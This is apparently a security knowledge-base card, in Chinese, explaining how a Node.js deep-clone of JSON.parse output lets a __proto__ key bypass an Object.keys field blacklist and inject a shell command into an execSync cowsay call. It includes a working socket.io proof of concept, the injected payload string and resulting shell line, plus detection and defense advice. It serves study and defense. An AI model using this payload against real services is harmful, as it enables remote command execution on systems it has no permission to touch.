---
id: web-nodejs-prototype-pollution-clone-proto-blacklist-command-injection
title: JSON.parse 的 __proto__ 自有键经深拷贝 clone（getOwnPropertyNames + newObj[key]=…）替换克隆对象原型：绕过 Object.keys 字段黑名单注入被禁 country 属性，流入 execSync 单引号拼接命令注入
type: scenario
domain: web
path: web/nodejs/prototype-pollution
technique: json-clone-proto-own-property-inherited-field-blacklist-bypass-command-injection
tags:
- nodejs
- javascript
- prototype-pollution
- json-parse
- clone
- blacklist-bypass
- command-injection
- execsync
- socket-io
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1427
  verified_at: '2026-12-20T14:23:52+08:00'
  notes: 已对照原文与全部 5 张图核对：JSON.parse 自有 __proto__ 键→clone 的 getOwnPropertyNames+newObj[key]=clone(...) 赋值替换克隆对象实例原型→绕过 Object.keys 字段黑名单注入被禁 country→execSync 单引号拼接 cowsay 命令注入，机制/步骤/源码片段与原文及图02/03一致；图01确认 ls 输出随 cowsay 广播回显，图05为 hoek 过滤 __proto__ 补丁。已修正原理段调试器观察的表述（改为原文复现的 {oops:'It works !'} 验证）。卡内不含赛事名/题名/域名/flag 值；domain=web 与 path 一致；原文无组件版本，未设 affected_versions；dedup 仅命中自身，related 候选（clone+黑名单 host、vm2 shellcode、qs、merge、dotted-key 等）均非同一利用链。
url: /docs/web/nodejs/prototype-pollution/web-nodejs-prototype-pollution-clone-proto-blacklist-command-injection/
draft: false
kb_aliases:
- JSON.parse clone 原型污染
- getOwnPropertyNames 深拷贝 __proto__
- 克隆对象原型被 __proto__ 替换
- __proto__ 绕过字段黑名单
- 被禁 country 字段经原型链读取
- Object.keys 黑名单绕过
- execSync 单引号拼接命令注入
---

## 一句话结论

服务端把客户端提交的 JSON 字符串 `JSON.parse` 后交给自写深拷贝 `clone()`；该 clone 用 `Object.getOwnPropertyNames(obj)` 取键（会列出 JSON.parse 生成的 `__proto__` 自有属性）并执行 `newObj[key] = clone(obj[key])`，当键是 `__proto__` 时这句赋值触发原型 setter，把克隆结果的原型整体替换为攻击者对象。于是 `{"name":"xxx","__proto__":{"country":"xxx';…;echo 'xxx"}}` 能通过用 `Object.keys` 做的字段黑名单校验（`__proto__` 不在黑名单里），克隆后 `country` 却作为继承属性可读，并被拼进 `execSync("cowsay '" + message + "'")` 的单引号字符串中，单引号闭合后任意命令执行、回显随 cowsay 消息返回，可直接读到 flag。

## 原理

- **JSON.parse 让 `__proto__` 成为普通自有数据属性**：`JSON.parse('{"__proto__":{"country":"x"}}')` 按规范用 CreateDataProperty 创建 `__proto__`，不触发原型 setter；此时 `__proto__` 只是自有键（调试器里 `oldObj.hasOwnProperty('__proto__') === true`），对象的原型仍是正常的 `Object.prototype`，`oldObj.country` 为 undefined。
- **clone 用 getOwnPropertyNames + 直接赋值，踩到 `__proto__` setter**：clone 对普通对象 `newObj = Object.create(Object.getPrototypeOf(obj))`，然后遍历 `Object.getOwnPropertyNames(obj)`（含非枚举键）逐个 `newObj[key] = clone(obj[key])`。`__proto__` 在源对象上是自有数据属性，所以会被枚举到；而 `newObj` 是普通对象，给它赋值 `newObj['__proto__'] = {...}` 走的是继承自 `Object.prototype` 的 `__proto__` accessor setter——效果是把 `newObj` 的 `[[Prototype]]` 整体换成 `clone(obj['__proto__'])` 这个攻击者对象（原文复现验证：JSON.parse 后 `oldObj.hasOwnProperty('__proto__') === true`，clone 后 `Object.getPrototypeOf(newObj)` 即为注入对象 `{oops: "It works !"}`，来源对象 `oldObj` 的原型正常）。注意这里被改的是**本次克隆结果的实例原型**，不是全局 `Object.prototype`；`newObj` 上也不会留下 `__proto__` 自有键（`newObj.hasOwnProperty('__proto__') === false`）。
- **为什么能绕过字段黑名单**：`validUser` 用 `Object.keys(inp)` 取顶层键，与黑名单 `["source","port","font","country","location","status","lastname"]` 比对；直接给顶层 `country` 赋值会被拒，但载荷把 `country` 藏在 `__proto__` 里——`Object.keys` 只能看到 `name` 与 `__proto__`（`__proto__` 不在黑名单），`name` 又是合法 `^[a-z0-9]+$`（`"xxx"`），校验通过。校验若发生在 clone 之前，看到的是 `["name","__proto__"]`；若发生在 clone 之后，看到的是 `["name"]`（`country` 是继承属性，`Object.keys` 看不到）——两种顺序都能过。
- **被禁字段的消费点**：`join`/`leave` 事件里取 `getUsername(client)`/`getCountry(client)` 后拼入 `helper.getAscii("User " + u + " living in " + c + " joined channel")`；`getAscii` 为 `e.execSync("cowsay '" + message + "'").toString()`。`message` 两端只有单引号包裹，`country` 取 `xxx';ls -al;echo 'xxx` 恰好闭合单引号，shell 实际执行 `cowsay 'User xxx living in xxx';ls -al;echo 'xxx joined channel'`，命令输出被 `.toString()` 回传并广播，构成带回显的命令注入。
- **name 为何不能直接注入**：`name` 被正则 `^[a-z0-9]+$/gi` 限制，只能用小写字母数字；所以攻击者把注入内容放进被黑名单禁止、只能经原型链“间接赋值”的 `country`。

## 触发条件

- Node.js 服务端把用户可控 JSON（本例为 socket.io 事件的 JSON 字符串）先 `JSON.parse`，再交给形如「`Object.getOwnPropertyNames` 取键 + `newObj[key] = clone(obj[key])` 递归赋值」的手写深拷贝。
- 校验层用 `Object.keys` 等只枚举自有键的方式做字段黑名单，且黑名单不含 `__proto__`；被禁字段是后续业务会读取的属性（本例 `country`）。
- 被禁字段最终流入命令拼接 sink（本例 `execSync("cowsay '" + msg + "'")` 单引号拼接）。
- 攻击者能触达注册（触发 clone）与 join/leave（触发 sink）两个入口。

## 利用步骤

1. 读源码定位：socket.io `register` 事件里 `newUser = helper.clone(JSON.parse(inUser))`；clone 用 `Object.getOwnPropertyNames` 并 `newObj[key] = clone(obj[key])`；`validUser` 用 `Object.keys` + 黑名单以及 `name` 正则校验；`join`/`leave` 事件调 `helper.getAscii("User " + u + " living in " + c + " joined channel")`，`getAscii` 是 `execSync("cowsay '" + message + "'")`。
2. 选定载体：`name` 受正则限制，把恶意串放进被黑名单禁用的 `country`，藏在 `__proto__` 对象里。
3. 发送注册事件（必须发原始 JSON 字符串，不能用对象字面量 `JSON.stringify`，见 PoC 坑点）：`{"name":"xxx","__proto__":{"country":"xxx';ls -al;echo 'xxx"}}`。
4. 服务端 JSON.parse → clone：新用户对象原型被替换，`getCountry` 沿原型链拿到恶意串。
5. 发送 `join` 事件触发 `getAscii`：shell 执行 `cowsay 'User xxx living in xxx';ls -al;echo 'xxx joined channel'`，`ls -al` 等输出随 cowsay 消息返回；改写 `country` 里的命令即可读取 flag。

## PoC

```js
// 客户端：socket.io 连接目标后
const io = require('socket.io-client')
const socket = io.connect('http://TARGET:80')

// 坑点：必须发“原始 JSON 字符串”。
// 若写 socket.emit('register', JSON.stringify({name:'xxx', __proto__:{country:'...'}}))，
// 对象字面量里的 __proto__ 是语法级原型 setter，不会成为自有键，JSON.stringify 不会序列化出 "__proto__"。
socket.emit('register', '{"name":"xxx","__proto__":{"country":"xxx\';ls -al;echo \'xxx"}}')
socket.emit('join', 'xxx')
```

```text
# 服务端实际执行的 shell（getAscii 拼接结果）：
cowsay 'User xxx living in xxx';ls -al;echo 'xxx joined channel'
# cowsay 消息 + ls -al 输出（含 flag 文件内容）一起广播回频道，即回显式 RCE
```

```js
// 本地验证 clone 行为（复现污染机制的最小片段）
function clone(obj) {
  if (typeof obj !== 'object' || obj === null) return obj
  var newObj = Object.create(Object.getPrototypeOf(obj))
  var keys = Object.getOwnPropertyNames(obj)
  for (var i = 0; i < keys.length; ++i) {
    var key = keys[i]
    var d = Object.getOwnPropertyDescriptor(obj, key)
    if (d && (d.get || d.set)) Object.defineProperty(newObj, key, d)
    else newObj[key] = clone(obj[key])          // key === '__proto__' 时触发 setter，替换 newObj 原型
  }
  return newObj
}
var oldObj = JSON.parse('{"__proto__":{"oops":"It works !"}}')
var newObj = clone(oldObj)
console.log(oldObj.oops, newObj.oops)           // undefined  It works !
console.log(oldObj.hasOwnProperty('__proto__'), newObj.hasOwnProperty('__proto__')) // true false
```

## 变体与关联

- 关联：[[web-nodejs-prototype-pollution-merge-json-parse]]（merge 深合并 → 污染全局 `Object.prototype`，本卡则是 clone 赋值 `__proto__` 只替换克隆结果的实例原型）；[[web-nodejs-prototype-pollution-clone-blacklist-host-config-injection]]（同为「字段黑名单被 `__proto__` 绕过」，但其污染落到 `Object.prototype`、sink 为 MySQL 连接 host → LOAD DATA LOCAL INFILE 读文件）；[[web-nodejs-prototype-pollution-json-clone-vm2-shellcode-backdoor]]（merge 污染 `{}.shellcode` → vm2）；[[web-nodejs-prototype-pollution-forin-inherited-command-exec]]（污染键被 `for...in` 枚举进 exec）。
- 变体：clone 若换成 `for...in` 递归 merge，同样的 `__proto__` 载荷会污染全局 `Object.prototype`（影响同进程后续所有对象，且后续响应可直接读取）；也可用 `constructor.prototype` 路径达到同类效果（视实现而定）。
- 变体：黑名单只查 `Object.keys` 时，任何被禁字段都可经 `__proto__` 注入（本例 country）；若正则/黑名单放过字段名本身，则无需原型污染直接注入。
- 变体：sink 端的单引号拼接 `execSync("cowsay '" + msg + "'")` 可换成任意引号上下文，跳出用 `'`、`"` 或 `$()`。
- 边界：本例污染仅作用于被克隆的该用户对象原型，进程重启/重新克隆即失；文章未给组件版本，未设 affected_versions。

## 检测与防御

- 检测：socket/HTTP 载荷中出现 `"__proto__"`、`constructor`、`prototype` 等键名；`clone`/merge 类函数处理用户对象后出现 `getPrototypeOf(obj) !== Object.prototype`；Web 进程内出现来自 `cowsay`/`sh -c` 的异常子进程与命令输出广播。
- 防御：深拷贝/合并时拒绝或跳过 `__proto__`/`constructor`/`prototype` 键（文章引用 hoek 的 patch：遍历键时 `if (key === '__proto__') continue;`）；校验用 `Object.getOwnPropertyNames`/`Reflect.ownKeys` 而非只查 `Object.keys`，并显式拒绝危险键；克隆结果用 `Object.create(null)` 或无原型对象；命令执行不要用字符串拼接进 shell，改用 `execFile`/`spawn` 传 argv 数组；对用户输出字段做白名单而非黑名单。
